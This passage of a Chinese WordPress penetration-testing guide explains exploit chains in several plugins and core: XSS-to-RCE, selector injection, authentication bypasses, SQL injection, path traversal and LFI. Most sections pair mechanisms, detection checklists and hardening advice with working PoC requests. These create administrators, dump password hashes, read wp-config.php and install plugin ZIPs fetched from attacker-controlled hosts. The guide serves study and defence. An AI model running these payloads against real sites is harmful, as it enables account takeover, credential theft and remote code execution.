公开 PoC 把非破坏性的路由混淆 `check` 与主动 SQLi 确认（`--confirm-sqli`）以及 `read --preset users` 操作分开。版本提示不是可达性证明，确认失败也可能由 WAF 造成<sup>[39]</sup>。若 SQLi 已确认，即使不进行后续的管理员创建步骤，也可能泄露密码哈希。相关认证影响见 [Account Takeover](../../User%20input/Bypasses/Account%20Takeover/README.md)<sup>[36][39]</sup>。

```bash
./wp2shell.py check https://target.example
./wp2shell.py check https://target.example --confirm-sqli
./wp2shell.py read https://target.example --preset users
```

### 6.1.3 条件与失败场景

- 完整利用链要求 WordPress 6.9.0–6.9.4 或 7.0.0–7.0.1；6.8.0–6.8.5 只有 SQL sink，不应视为暴露于完整链。对应修复版本为 6.8.6、6.9.5、7.0.2（CVE-2026-60137、CVE-2026-63030）<sup>[36][37][38]</sup>。
- 持久外部对象缓存会改变全行查询路径，可能阻止 `UNION`/RCE 路线<sup>[35][36]</sup>。
- 版本提示不是可达性证明；确认失败也可能来自 WAF<sup>[39]</sup>。

## 6.2 WPXStrike：XSS 到 RCE 的工具化

WPXStrike（[WPXStrike](https://github.com/nowak0x01/WPXStrike)）用于把 WordPress 中的 XSS 升级为 RCE 或其他严重影响的脚本<sup>[17]</sup>。其 README 声明支持 WordPress 4.X.X、5.X.X、6.X.X，但是否适用取决于具体版本、配置与浏览器行为。

- **权限提升**：在 WordPress 中创建用户。
- **（RCE）自定义插件（后门）上传**：上传自定义插件（后门）。
- **（RCE）内置插件编辑**：编辑 WordPress 内置插件。
- **（RCE）内置主题编辑**：编辑 WordPress 内置主题。
- **（自定义）自定义利用**：针对第三方 WordPress 插件/主题的自定义利用。

## 6.3 登录解析差异 → DOM clobbering → RCE（XSS2Shell）

### 6.3.1 机制

WordPress 核心在 2026 年 8 月安全回移之前（7.0.3 修复）存在一个预认证登录页 XSS；当已登录的单站点管理员访问攻击者控制的页面时，可链式触发 PHP 执行。值得关注的是若干单独能力有限的原语的组合，而不是单个 CVE<sup>[19][20]</sup>。

根因是**解析差异**。无效用户名经过 `sanitize_user()`/`wp_strip_all_tags()`；PHP `strip_tags()` 把 `< area ...>`（`<` 后有空白）当作文本，而后续 `wp_kses_post()` pass 把它解释为允许的 `<area>` 元素。于是本应为纯文本的值在 `wp-login.php` 上变成了攻击者可控的 DOM<sup>[19]</sup>。

浏览器侧链条结合了 DOM clobbering（待建）与 SOME（待建）<sup>[19]</sup>，步骤如下；XSS 的基础分类与利用见 [XSS](../../User%20input/Reflected%20Values/XSS/README.md)。

1. 注入 ID/class 与全局入队的 `user-profile.js` 所用选择器匹配的元素。其自动密码生成器点击会到达颜色方案 handler；两个缺失的 input 都求值为 `undefined`，使相等性检查通过。
2. 用 `<area id=ajaxurl href=...>` clobber 原本未定义的全局 `ajaxurl`。jQuery 把元素强制转换为字符串时，其 `href` 成为 AJAX 目标。
3. 把该请求指向同源 REST index，带上 `_method=GET` 与 `_jsonp=<callback>`。JavaScript 响应会被 jQuery 求值；`_envelope=1` 可让内部 REST 响应为错误时外层响应仍保持 200。
4. 演示的 RCE 链中，子窗口对同源 opener 中的 Application Password 审批表单执行受限回调，例如 `window.opener.approve.click`。获批的凭据被投递到攻击者的 `success_url`。
5. 使用管理员的 Application Password 发起已认证 REST 调用，以 `unfiltered_html` 发布 JavaScript，把管理员导航到该内容，然后利用管理员 cookie 上下文获取插件上传 nonce，并上传包含可直接访问 PHP 文件的 ZIP。最后一步仍依赖受害者为具有相关能力的单站点管理员。

### 6.3.2 怎么用

以下是最小化的授权测试表单，仅覆盖预认证 XSS 原语。每个 `<` 后紧跟的空白很重要<sup>[19]</sup>。

```html
<form id="poc" method="post" action="https://target.example/wp-login.php">
  <input type="hidden" name="log" value='< area id=ajaxurl href="/?rest_route=/&amp;_method=GET&amp;_jsonp=alert&amp;_envelope=1">< div id=color-picker class=reset-pass-submit>< button class="wp-generate-pw color-option">X'>
  <input type="hidden" name="pwd" value="x">
</form>
<script>document.getElementById('poc').submit()</script>
```

从该链可提炼的检测指标：`log` 值中出现 `<` 加空白再接 `area`、`div` 或 `button`；同时组合 `_jsonp`、`_method` 与 `_envelope` 的 REST 请求；对 `authorize-application.php` 的异常访问；新建的 Application Password；REST 创建页面后紧接插件 ZIP 上传；以及直接请求新创建的插件 PHP 文件<sup>[19]</sup>。

### 6.3.3 条件与失败场景

- 受害者为已登录的单站点管理员，并访问攻击者控制的页面。
- 最后阶段依赖受害者的单站点管理员 capability。
- WordPress 7.0.3 对失败登录值做了转义，并宣布对仍受安全维护的分支回移；仅凭版本字符串不足以判断，必须确认实际安装了适用的安全构建/回移<sup>[19][20]</sup>。

## 6.4 主题选择器注入 → 未激活主题安装器 RCE（Click2Shell）

### 6.4.1 机制

值得关注的变体是**跨解析器选择器注入**：同一个 URL 值先被服务端/API 规范化，之后原始值又被插入 CSS/jQuery 选择器。在受影响的 WordPress Core 主题安装流程中，Themes API 把构造值归一化为合法的目录 slug，而 `wp-admin/js/theme.js` 保留了标点并执行 `$(selector).trigger('click')`。于是浏览器成为 confused deputy，用管理员的会话、capability 与 nonce 点击了真正的 **Install** 控件；这是客户端、类 CSRF 的强制动作，而不是任意 JavaScript 执行<sup>[32]</sup>。

### 6.4.2 怎么用

在授权的隔离测试中，先选一个未安装的官方主题。引号闭合 `data-slug` 属性选择器，子组合器下降到返回的主题卡片，CSS 注释吃掉应用追加的后缀<sup>[32]</sup>：

```http
GET /wp-admin/theme-install.php?theme=twentytwenty%22%5D%3E%2A%3E%2A%3E%2A%2F%2A HTTP/1.1
Host: wordpress.example
```

概念上，浏览器会求值类似 `div[data-slug="twentytwenty"]>*>*>*/*"]` 的选择器，然后触发点击。未修改的路由是有用的负对照：它应打开预览而不安装包。该原语被限制在当前可用的 WordPress.org 目录主题，本身**不会**上传攻击者提供的主题归档<sup>[32]</sup>。

第二阶段的重要观察是：**已安装不等于惰性**。Customizer 请求可以加载未激活主题的 `functions.php`，使其注册诸如已认证 `wp_ajax_...` 动作之类的钩子，即使另一个主题仍处于激活状态<sup>[32]</sup>：

```http
POST /wp-admin/admin-ajax.php?wp_customize=on&customize_theme=<theme-slug> HTTP/1.1
Host: wordpress.example
Cookie: wordpress_logged_in_...=...
Content-Type: application/x-www-form-urlencoded

action=<ajax-action>&plugin_details[plugin_url]=https://attacker.example/test.zip&plugin_details[plugin_main_file]=proof.php
```

应审计激活前代码中的 AJAX 回调，尤其是接受远程归档 URL、目标/插件标识符或入口文件名的回调。如果此类回调同时缺少 action nonce 与 capability 检查，跨源表单就能利用受害者的已认证浏览器，把 PHP 下载并解包到 `wp-content/plugins/` 并加载选定入口。演示链使用 Mobile Repair Zone 2.5.4，但可复用的技术是搜索任何可安装主题中在预览、导入、安装或兼容性初始化期间可达的敏感钩子<sup>[32]</sup>。

多请求链可在不读取跨源响应的情况下投递：在具名弹窗中打开构造的安装器 URL，让受害者必要时完成正常登录，等待安装完成，然后向 Customizer/AJAX URL 提交一个 `target` 指向同一具名窗口的隐藏表单。弹窗拦截、安装延迟、SameSite cookie 策略与受害者的实际 capability 都必须显式测试。环境凭据投递见 [CSRF](../../User%20input/Forms-WebSockets-PostMsgs/Cross%20Site%20Request%20Forgery/README.md)，相关特权 DOM 方法执行模式见 SOME（待建）<sup>[32]</sup>。

源码审计时，追踪 URL/fragment 值进入选择器 API 后再跟着 `.click()`/`.trigger()` 的路径，并比较每个消费者如何规范化该值。把这一解析差异检查加入 Web 漏洞方法论（待建）与 DOM/客户端 source-to-sink 审计（待建）。应针对选择器语法转义不可信片段，并将匹配限制在预期节点类型；Core 修复把 sink 改为以下模式<sup>[33]</sup>：

```javascript
$( 'div.theme[data-slug="' + $.escapeSelector( slug ) + '"]' ).trigger( 'click' );
```

对每个敏感 `wp_ajax_` handler，用 `check_ajax_referer()` 校验动作专属 nonce，**并**用 `current_user_can()` 独立强制所需 capability；nonce 是 CSRF 控制，不是授权。避免客户端选择包 URL 与可执行入口，并把每个已安装主题/插件视为已部署的 PHP，即使尚未激活<sup>[24][27][32]</sup>。

### 6.4.3 条件与失败场景

- 原语只限于当前可用的 WordPress.org 目录主题，不能直接上传攻击者归档<sup>[32]</sup>。
- 多请求链受弹窗拦截、安装延迟、SameSite cookie 策略与受害者 capability 影响，需要逐项测试<sup>[32]</sup>。
- WordPress 7.1.1 随 Core 修复发布，并对符合条件的分支宣布安全回移。更新 Core 会移除强制安装的选择器 gadget，但不会修复第三方主题自身不安全的安装器回调，因此链条的两部分都必须处置<sup>[33][34]</sup>。

# 0x07 未授权认证与授权绕过

## 7.1 Trusted-header REST 身份伪造（WooCommerce Payments ≤ 5.6.1）

### 7.1.1 机制

部分插件为内部集成或反向代理实现「可信头」捷径，并用该头为 REST 请求设置当前用户上下文。如果该头没有被上游组件以密码学方式绑定到请求，攻击者就能伪造它，以管理员身份命中特权 REST 路由<sup>[6][7]</sup>。

- 影响：通过核心 users REST 路由创建新管理员，未授权提权到 admin。
- 示例头：`X-Wcpay-Platform-Checkout-User: 1`（强制用户 ID 1，通常是第一个管理员账号）。
- 被利用路由：`POST /wp-json/wp/v2/users`，携带提升后的 role 数组。

### 7.1.2 怎么用

```http
POST /wp-json/wp/v2/users HTTP/1.1
Host: <WP HOST>
User-Agent: Mozilla/5.0
Accept: application/json
Content-Type: application/json
X-Wcpay-Platform-Checkout-User: 1
Content-Length: 114

{"username": "honeypot", "email": "wafdemo@patch.stack", "password": "demo", "roles": ["administrator"]}
```

原因：插件把客户端可控的头映射为认证状态并跳过 capability 检查；WordPress 核心会为该路由检查相应用户创建能力，但脆弱插件通过直接从请求头设置当前用户上下文，绕过了预期的认证边界。

成功指标：HTTP 201 且响应体描述创建的用户；`wp-admin/users.php` 中出现新的管理员用户。

### 7.1.3 条件与检测

- 条件：上游没有以密码学方式绑定该头；插件版本 ≤ 5.6.1，修复版本 5.6.2（CVE-2023-28121）<sup>[6]</sup>。

检测清单：

- grep `getallheaders()`、`$_SERVER['HTTP_...']` 或读取自定义头设置用户上下文的 vendor SDK（例如 `wp_set_current_user()`、`wp_set_auth_cookie()`）。
- 审查 REST 注册，寻找缺少稳健 `permission_callback`、转而依赖请求头的特权回调。
- 查找仅由头部值把关、内部调用 `wp_insert_user`/`wp_create_user` 的核心用户管理函数用法。

## 7.2 社交登录 AJAX 回退 → 账号接管（Jobmonster ≤ 4.7.9）

### 7.2.1 机制

许多主题/插件通过 `admin-ajax.php` 提供社交登录辅助函数。如果未认证 AJAX action（`wp_ajax_nopriv_...`）在 provider 数据缺失时信任客户端提供的标识符，随后调用 `wp_set_auth_cookie()`，就构成完整的认证绕过<sup>[10]</sup>。

典型缺陷模式（简化）：

```php
public function check_login() {
    // ... request parsing ...
    switch ($_POST['using']) {
        case 'fb':     /* set $user_email from verified Facebook token */ break;
        case 'google': /* set $user_email from verified Google token   */ break;
        // other providers ...
        default: /* unsupported/missing provider – execution continues */ break;
    }

    // FALLBACK: trust POSTed "id" as email if provider data missing
    $user_email = !empty($user_email)
        ? $user_email
        : (!empty($_POST['id']) ? esc_attr($_POST['id']) : '');

    if (empty($user_email)) {
        wp_send_json(['status' => 'not_user']);
    }

    $user = get_user_by('email', $user_email);
    if ($user) {
        wp_set_auth_cookie($user->ID, true); // 🔥 logs requester in as that user
        wp_send_json(['status' => 'success', 'message' => 'Login successfully.']);
    }
    wp_send_json(['status' => 'not_user']);
}
// add_action('wp_ajax_nopriv_<social_login_action>', [$this, 'check_login']);
```

可利用原因：

- 通过 `admin-ajax.php`（`wp_ajax_nopriv_...` action）未认证可达。
- 状态变更前没有 nonce/capability 检查。
- 缺少 OAuth/OpenID provider 校验；default 分支接受攻击者输入。
- `get_user_by('email', $_POST['id'])` 后紧接 `wp_set_auth_cookie($uid)`，会把请求者认证为任意已有邮箱对应的用户。

### 7.2.2 怎么用

- 前提：攻击者能访问 `/wp-admin/admin-ajax.php`，并知道或猜到有效用户邮箱。
- 把 provider 设为不支持的值（或省略），进入 default 分支并传入 `id=<victim_email>`。

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: victim.tld
Content-Type: application/x-www-form-urlencoded

action=<vulnerable_social_login_action>&using=bogus&id=admin%40example.com
```

```bash
curl -i -s -X POST https://victim.tld/wp-admin/admin-ajax.php \
  -d "action=<vulnerable_social_login_action>&using=bogus&id=admin%40example.com"
```

成功指标：HTTP 200，JSON 体类似 `{"status":"success","message":"Login successfully."}`；`Set-Cookie: wordpress_logged_in_*` 被设置给受害者用户，后续请求已认证。

查找 action 名：

- 检查主题/插件中社交登录代码的 `add_action('wp_ajax_nopriv_...', '...')` 注册（例如 `framework/add-ons/social-login/class-social-login.php`）。
- grep AJAX handler 中的 `wp_set_auth_cookie()`、`get_user_by('email', ...)`。

### 7.2.3 条件、检测与加固

检测清单：

- Web 日志中出现未认证 `POST /wp-admin/admin-ajax.php`，携带社交登录 action 与 `id=<email>`。
- 紧接着同一 IP/User-Agent 的已认证流量之前，出现返回成功 JSON 的 200 响应。

加固：

- 不要从客户端输入派生身份；只接受来自已验证 provider token/ID 的邮箱/ID。
- 即使用于登录辅助，也要求 CSRF nonce 与 capability 检查；除非严格必要，不要注册 `wp_ajax_nopriv_`。
- 在服务端校验 OAuth/OIDC 响应；拒绝缺失或无效的 provider（不要回退到 POST id）。
- 在修复前可考虑临时禁用社交登录或在边缘虚拟补丁（阻断脆弱 action）。

修复后的行为（Jobmonster 4.8.0）：移除了对 `$_POST['id']` 的不安全回退；`$user_email` 必须来自 `switch($_POST['using'])` 中已验证的 provider 分支。

## 7.3 REST key 铸造（OttoKit/SureTriggers ≤ 1.0.82）

### 7.3.1 机制

部分插件暴露无需验证调用者 capability 即可铸造可复用「connection key」或 token 的 REST 端点。如果路由仅凭可猜测属性（例如用户名）认证，且没有把 key 绑定到具有 capability 检查的用户/会话，任何未授权攻击者都能铸造 key 并调用特权动作（创建管理员、插件动作 → RCE）<sup>[12]</sup>。

- 脆弱路由（示例）：`sure-triggers/v1/connection/create-wp-connection`
- 缺陷：接受用户名，签发 connection key 时没有 `current_user_can()` 或严格的 `permission_callback`
- 影响：把铸造的 key 链到内部特权动作，实现完全接管

### 7.3.2 怎么用

```bash
# 1) Obtain key (unauthenticated). Exact payload varies per plugin
curl -s -X POST "https://victim.tld/wp-json/sure-triggers/v1/connection/create-wp-connection" \
  -H 'Content-Type: application/json' \
  --data '{"username":"admin"}'
# → {"key":"<conn_key>", ...}

# 2) Call privileged plugin action using the minted key (namespace/route vary per plugin)
curl -s -X POST "https://victim.tld/wp-json/sure-triggers/v1/users" \
  -H 'Content-Type: application/json' \
  -H 'X-Connection-Key: <conn_key>' \
  --data '{"username":"pwn","email":"p@t.ld","password":"p@ss","role":"administrator"}'
```

可利用原因：敏感 REST 路由仅由低熵身份证明（用户名）保护，或缺少 `permission_callback`；没有 capability 强制；铸造的 key 被当作通用绕过。

### 7.3.3 条件、检测与加固

- 条件：插件版本 ≤ 1.0.82，修复版本 1.0.83（CVE-2025-27007）；准确 payload 与 namespace/route 因插件而异，PoC 是示例，需要按目标确认<sup>[12]</sup>。

检测清单：

- grep 插件代码中的 `register_rest_route(..., [ 'permission_callback' => '__return_true' ])`。
- 查找任何基于请求提供的身份（用户名/邮箱）签发 token/key、却不绑定到已认证用户或 capability 的路由。
- 查找后续接受铸造 token/key、且在服务端不做 capability 检查的路由。

加固：

- 任何特权 REST 路由的 `permission_callback` 都必须强制所需的 `current_user_can()`。
- 不要从客户端提供的身份铸造长期 key；如确需，在认证后签发短期、绑定用户的 token，并在使用时重新检查 capability。
- 校验调用者用户上下文（仅 `wp_set_current_user` 不够），拒绝 `!is_user_logged_in() || !current_user_can(<cap>)` 的请求。

## 7.4 Nonce 门禁误用 → 任意插件安装（FunnelKit Automations ≤ 3.5.3）

### 7.4.1 机制

Nonce 防的是 CSRF，不是授权。如果代码把 nonce 通过当作绿灯，随后对特权操作（例如安装/激活插件）跳过 capability 检查，未授权攻击者就可能满足弱 nonce 要求，并通过安装后门或脆弱插件达到 RCE<sup>[13]</sup>。

- 脆弱路径：`plugin/install_and_activate`
- 缺陷：弱 nonce hash 校验；nonce「通过」后没有 `current_user_can('install_plugins'|'activate_plugins')`
- 影响：通过任意插件安装/激活实现完全接管

### 7.4.2 怎么用

PoC 的形态取决于插件，仅作示意：

```bash
curl -i -s -X POST https://victim.tld/wp-json/<fk-namespace>/plugin/install_and_activate \
  -H 'Content-Type: application/json' \
  --data '{"_nonce":"<weak-pass>","slug":"hello-dolly","source":"https://attacker.tld/mal.zip"}'
```

### 7.4.3 条件、检测与加固

- 条件：插件版本 ≤ 3.5.3，修复版本 3.6.0（CVE-2025-1562）；「weak nonce hash check」的具体机制未展开，PoC 标注为 illustrative only；实际命名空间/路由需按目标确认<sup>[13]</sup>。

检测清单：

- REST/AJAX handler 修改插件/主题时只调用 `wp_verify_nonce()`/`check_admin_referer()`，没有 capability 检查。
- 任何在 nonce 校验后设置 `$skip_caps = true` 的代码路径。

加固：

- 始终把 nonce 仅当作 CSRF 令牌；无论 nonce 状态如何都强制 capability 检查。
- 在到达安装器代码前要求 `current_user_can('install_plugins')` 与 `current_user_can('activate_plugins')`。
- 拒绝未认证访问；避免为特权流程暴露 nopriv AJAX action。

## 7.5 Subscriber+ AJAX 安装器（Motors ≤ 5.6.81）

### 7.5.1 机制

Patchstack 的分析（参考资料 [16]）展示了 Motors 主题如何提供一个用于安装其配套插件的已认证 AJAX 辅助函数<sup>[16]</sup>：

```php
add_action('wp_ajax_mvl_theme_install_base', 'mvl_theme_install_base');

function mvl_theme_install_base() {
    check_ajax_referer('mvl_theme_install_base', 'nonce');

    $plugin_url  = sanitize_text_field($_GET['plugin']);
    $plugin_slug = 'motors-car-dealership-classified-listings';

    $upgrader = new Plugin_Upgrader(new Motors_Theme_Plugin_Upgrader_Skin(['plugin' => $plugin_slug]));
    $upgrader->install($plugin_url);
    mvl_theme_activate_plugin($plugin_slug);
}
```

- 只调用了 `check_ajax_referer()`；没有 `current_user_can('install_plugins')` 或 `current_user_can('activate_plugins')`。
- nonce 嵌入在 Motors 管理页中，因此任何能打开 `/wp-admin/` 的 Subscriber 都能从 HTML/JS 复制它。
- handler 信任攻击者可控的 `plugin` 参数（从 `$_GET` 读取）并传入 `Plugin_Upgrader::install()`，任意远程 ZIP 会被下载到 `wp-content/plugins/`。
- 安装后主题无条件调用 `mvl_theme_activate_plugin()`，保证攻击者插件的 PHP 代码执行。

### 7.5.2 怎么用

1. 注册或攻陷一个低权账户（Subscriber 足够），从 Motors 仪表盘 UI 获取 `mvl_theme_install_base` nonce。
2. 构造插件 ZIP，顶层目录匹配预期 slug `motors-car-dealership-classified-listings/`，并在 `*.php` 入口中植入后门或 webshell。
3. 托管 ZIP，把 handler 指向你的 URL 触发安装：

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: victim.tld
Cookie: wordpress_logged_in_=...
Content-Type: application/x-www-form-urlencoded

action=mvl_theme_install_base&nonce=<leaked_nonce>&plugin=https%3A%2F%2Fattacker.tld%2Fmotors-car-dealership-classified-listings.zip
```

由于 handler 读取 `$_GET['plugin']`，同一 payload 也可以通过查询字符串发送。

### 7.5.3 条件、检测与加固

- 条件：Subscriber 能打开 `/wp-admin/` 并读取 nonce；主题版本 ≤ 5.6.81<sup>[16]</sup>。

检测清单：

- 搜索主题/插件中连接到 `wp_ajax_*` 钩子、且没有 capability 检查的 `Plugin_Upgrader`、`Theme_Upgrader` 或自定义 `install_plugin.php` 辅助函数。
- 检查任何接受 `plugin`、`package`、`source` 或 `url` 参数并喂给 upgrader API 的 handler，尤其是 slug 硬编码但 ZIP 内容未校验时。
- 审查为安装器动作暴露 nonce 的管理页：如果 Subscriber 能加载该页，就应假定 nonce 已泄露。

加固：

- 在 nonce 校验后用 `current_user_can('install_plugins')` 与 `current_user_can('activate_plugins')` 把关安装器 AJAX 回调；Motors 5.6.82 引入该检查修复缺陷。
- 拒绝不可信 URL：只允许捆绑 ZIP 或可信仓库，或强制签名下载清单。
- 严格把 nonce 当作 CSRF 令牌；它不提供授权，绝不应替代 capability 检查。

## 7.6 过期角色恢复（ASE ≤ 7.6.2.1）

### 7.6.1 机制

许多插件通过把原始角色保存在 user meta 中来实现「以某角色查看」或临时角色切换。如果恢复路径只依赖请求参数（例如 `$_REQUEST['reset-for']`）与插件维护的列表，而不检查 capability 和有效 nonce，就构成垂直提权。

真实案例出现在 Admin and Site Enhancements（ASE）插件（≤ 7.6.2.1）。reset 分支根据 `reset-for=<username>` 恢复角色，前提是该用户名出现在内部数组 `$options['viewing_admin_as_role_are']` 中，但在移除当前角色并从 user meta `_asenha_view_admin_as_original_roles` 重新添加保存角色之前，既没有 `current_user_can()` 检查，也没有 nonce 校验<sup>[3][4]</sup>：

```php
// Simplified vulnerable pattern
if ( isset( $_REQUEST['reset-for'] ) ) {
    $reset_for_username = sanitize_text_field( $_REQUEST['reset-for'] );
    $usernames = get_option( ASENHA_SLUG_U, [] )['viewing_admin_as_role_are'] ?? [];

    if ( in_array( $reset_for_username, $usernames, true ) ) {
        $u = get_user_by( 'login', $reset_for_username );
        foreach ( $u->roles as $role ) { $u->remove_role( $role ); }
        $orig = (array) get_user_meta( $u->ID, '_asenha_view_admin_as_original_roles', true );
        foreach ( $orig as $r ) { $u->add_role( $r ); }
    }
}
```

可利用原因：

- 信任 `$_REQUEST['reset-for']` 与插件 option，没有服务端授权。
- 如果用户此前在 `_asenha_view_admin_as_original_roles` 中保存过更高权限，随后被降权，就能通过 reset 路径恢复。
- 在某些部署中，任何已认证用户都可以为仍存在于 `viewing_admin_as_role_are` 中的其他用户名触发 reset（授权破坏）。

### 7.6.2 怎么用

```bash
# While logged in as the downgraded user (or any auth user able to trigger the code path),
# hit any route that executes the role-switcher logic and include the reset parameter.
# The plugin uses $_REQUEST, so GET or POST works. The exact route depends on the plugin hooks.
curl -s -k -b 'wordpress_logged_in=...' \
  'https://victim.example/wp-admin/?reset-for=<your_username>'
```

在脆弱构建上，这会移除当前角色并重新添加保存的原始角色（例如 `administrator`），从而实现提权。

### 7.6.3 条件与检测

- 条件：目标用户此前拥有更高权限并已被降权；确切触发路由取决于插件钩子；修复版本 7.6.3 体现在参考资料 [4] 的 changeset 中<sup>[3][4]</sup>。

检测清单：

- 寻找在 user meta 中持久化「原始角色」的角色切换功能（例如 `_asenha_view_admin_as_original_roles`）。
- 识别符合以下特征的 reset/restore 路径：
  - 从 `$_REQUEST`/`$_GET`/`$_POST` 读取用户名。
  - 修改角色通过 `add_role()`/`remove_role()`，且没有 `current_user_can()` 与 `wp_verify_nonce()`/`check_admin_referer()`。
  - 基于插件 option 数组（例如 `viewing_admin_as_role_are`）而不是操作者的 capability 做授权。

## 7.7 Cookie 信任的用户切换（Service Finder ≤ 6.1）

### 7.7.1 机制

部分插件把用户切换辅助函数挂到公共 `init` 钩子，并从客户端可控 cookie 派生身份。如果代码调用 `wp_set_auth_cookie()` 时没有验证认证、capability 与有效 nonce，任何未登录访问者都能强制以任意用户 ID 登录。

Service Finder Bookings ≤ 6.1 的典型脆弱模式（简化）<sup>[8][9]</sup>：

```php
function service_finder_submit_user_form(){
    if ( isset($_GET['switch_user']) && is_numeric($_GET['switch_user']) ) {
        $user_id = intval( sanitize_text_field($_GET['switch_user']) );
        service_finder_switch_user($user_id);
    }
    if ( isset($_GET['switch_back']) ) {
        service_finder_switch_back();
    }
}
add_action('init', 'service_finder_submit_user_form');

function service_finder_switch_back() {
    if ( isset($_COOKIE['original_user_id']) ) {
        $uid = intval($_COOKIE['original_user_id']);
        if ( get_userdata($uid) ) {
            wp_set_current_user($uid);
            wp_set_auth_cookie($uid);  // 🔥 sets auth for attacker-chosen UID
            do_action('wp_login', get_userdata($uid)->user_login, get_userdata($uid));
            setcookie('original_user_id', '', time() - 3600, '/');
            wp_redirect( admin_url('admin.php?page=candidates') );
            exit;
        }
        wp_die('Original user not found.');
    }
    wp_die('No original user found to switch back to.');
}
```

可利用原因：

- 公共 `init` 钩子使 handler 对未登录用户可达（没有 `is_user_logged_in()` 守卫）。
- 身份来自客户端可修改的 cookie（`original_user_id`）。
- 直接调用 `wp_set_auth_cookie($uid)`，把请求者登录为该用户，没有任何 capability/nonce 检查。

### 7.7.2 怎么用

```http
GET /?switch_back=1 HTTP/1.1
Host: victim.example
Cookie: original_user_id=1
User-Agent: PoC
Connection: close
```

### 7.7.3 条件、检测与加固

- 条件：插件版本 ≤ 6.1；`original_user_id` cookie 由客户端控制。参考资料 [8] 的标题标注 Unpatched，正文未给出修复版本<sup>[8]</sup>。
- 检测：监控未认证请求中携带 `switch_back` 与异常 `original_user_id`，并关注随后以其他用户身份出现的认证流量。
- 加固：身份必须来自服务端会话；切换操作要求认证、capability 与 nonce；不要从 cookie 直接调用 `wp_set_auth_cookie()`。

# 0x08 未授权注入与文件操作

## 8.1 WP Job Portal SQLi（≤ 2.3.2）

### 8.1.1 机制

WP Job Portal 招聘插件暴露 **savecategory** 任务，最终在 `modules/category/model.php::validateFormData()` 中执行以下脆弱代码<sup>[2]</sup>：

```php
$category  = WPJOBPORTALrequest::getVar('parentid');
$inquery   = ' ';
if ($category) {
    $inquery .= " WHERE parentid = $category ";   // <-- direct concat ✗
}
$query  = "SELECT max(ordering)+1 AS maxordering FROM "
        . wpjobportal::$_db->prefix . "wj_portal_categories " . $inquery; // executed later
```

问题：

1. **未清洗的用户输入**——`parentid` 直接来自 HTTP 请求。
2. **WHERE 子句中的字符串拼接**——没有 `is_numeric()`、`esc_sql()` 或预处理语句。
3. **未认证可达**——动作虽经 `admin-post.php` 执行，但唯一检查是 **CSRF nonce**（`wp_verify_nonce()`），任何访问者都能从嵌入短码 `[wpjobportal_my_resumes]` 的公开页面获取它。

### 8.1.2 怎么用

1. 获取新 nonce：

```bash
curl -s https://victim.com/my-resumes/ | grep -oE 'name="_wpnonce" value="[a-f0-9]+' | cut -d'"' -f4
```

2. 滥用 `parentid` 注入任意 SQL：

```bash
curl -X POST https://victim.com/wp-admin/admin-post.php \
     -d 'task=savecategory' \
     -d '_wpnonce=<nonce>' \
     -d 'parentid=0 OR 1=1-- -' \
     -d 'cat_title=pwn' -d 'id='
```

用受影响版本文档中描述的响应行为确认注入（例如受控的布尔或时间差异）；该查询路径本身不会打印任意选中的列。

### 8.1.3 条件与失败场景

- 需要从嵌入 `[wpjobportal_my_resumes]` 短码的公开页面取得有效 nonce。
- 该查询路径不回显列，确认需要布尔或时间盲注。
- 插件版本 ≤ 2.3.2；修复版本 2.3.3（CVE-2025-48274）<sup>[2]</sup>。
- SQL 注入基础见 [SQL Injection](../../User%20input/Search/SQL%20Injection/README.md)。

## 8.2 Depicter SQLi（≤ 3.6.1）

### 8.2.1 机制

多个 `depicter-*` action 消费 `s`（search）参数，并在未参数化的情况下拼进 SQL 查询<sup>[14]</sup>。

- 参数：`s`（search）
- 缺陷：WHERE/LIKE 子句中直接字符串拼接；没有预处理语句或清洗
- 影响：数据库渗漏（用户、哈希）、横向移动

### 8.2.2 怎么用

```bash
# Replace action with the affected depicter-* handler on the target
curl -G "https://victim.tld/wp-admin/admin-ajax.php" \
  --data-urlencode 'action=depicter_search' \
  --data-urlencode "s=' UNION SELECT user_login,user_pass FROM wp_users-- -"
```

只给出 `depicter_search` 一个示例 action，实际受影响 action 列表未给出；UNION 的列数与回显条件也未说明<sup>[14]</sup>。

### 8.2.3 条件、检测与加固

- 条件：插件版本 ≤ 3.6.1；修复版本 3.6.2（CVE-2025-2011）<sup>[14]</sup>。

检测清单：

- grep `depicter-*` action handler，以及 SQL 中直接使用 `$_GET['s']` 或 `$_POST['s']` 的代码。
- 审查传给 `$wpdb->get_results()`/`query()` 且拼接 `s` 的自定义查询。

加固：

- 始终使用 `$wpdb->prepare()` 或 wpdb 占位符；在服务端拒绝意外的元字符。
- 为 `s` 增加严格 allowlist，并归一化到预期字符集/长度。

## 8.3 WP Job Portal 任意文件下载（≤ 2.3.2）

### 8.3.1 机制

另一个任务 **downloadcustomfile** 允许访问者通过路径穿越下载磁盘上的任意文件。脆弱 sink 位于 `modules/customfield/model.php::downloadCustomUploadedFile()`<sup>[2]</sup>：

```php
$file = $path . '/' . $file_name;
...
echo $wp_filesystem->get_contents($file); // raw file output
```

`$file_name` 由攻击者控制，未经清洗即拼接。唯一门禁仍是可以从简历页面获取的 **CSRF nonce**。

### 8.3.2 怎么用

```bash
curl -G https://victim.com/wp-admin/admin-post.php \
     --data-urlencode 'task=downloadcustomfile' \
     --data-urlencode '_wpnonce=<nonce>' \
     --data-urlencode 'upload_for=resume' \
     --data-urlencode 'entity_id=1' \
     --data-urlencode 'file_name=../../../wp-config.php'
```

服务器返回 `wp-config.php` 的内容，泄露数据库凭据与认证密钥。

### 8.3.3 条件与失败场景

- 需要有效 nonce；下载根路径决定穿越深度。
- 插件版本 ≤ 2.3.2；修复版本 2.3.3（CVE-2025-48273）<sup>[2]</sup>。
- 影响上限取决于 Web 服务器用户的读权限。

## 8.4 Kubio LFI（≤ 2.5.1）

### 8.4.1 机制

在模板参数中接受攻击者可控路径而不做归一化/包含限制，会允许读取任意本地文件；如果可包含的 PHP/日志文件被拉入运行时，有时还能代码执行<sup>[15]</sup>。

- 参数：`__kubio-site-edit-iframe-classic-template`
- 缺陷：没有归一化/allowlist；允许穿越
- 影响：机密泄露（`wp-config.php`）；在特定环境（日志投毒、可包含 PHP）中可能 RCE

### 8.4.2 怎么用

```bash
curl -i "https://victim.tld/?__kubio-site-edit-iframe-classic-template=../../../../wp-config.php"
```

### 8.4.3 条件、检测与加固

- 条件：插件版本 ≤ 2.5.1，修复版本 2.5.2（CVE-2025-2294）；深层穿越需要与目标路径匹配的目录深度<sup>[15]</sup>。
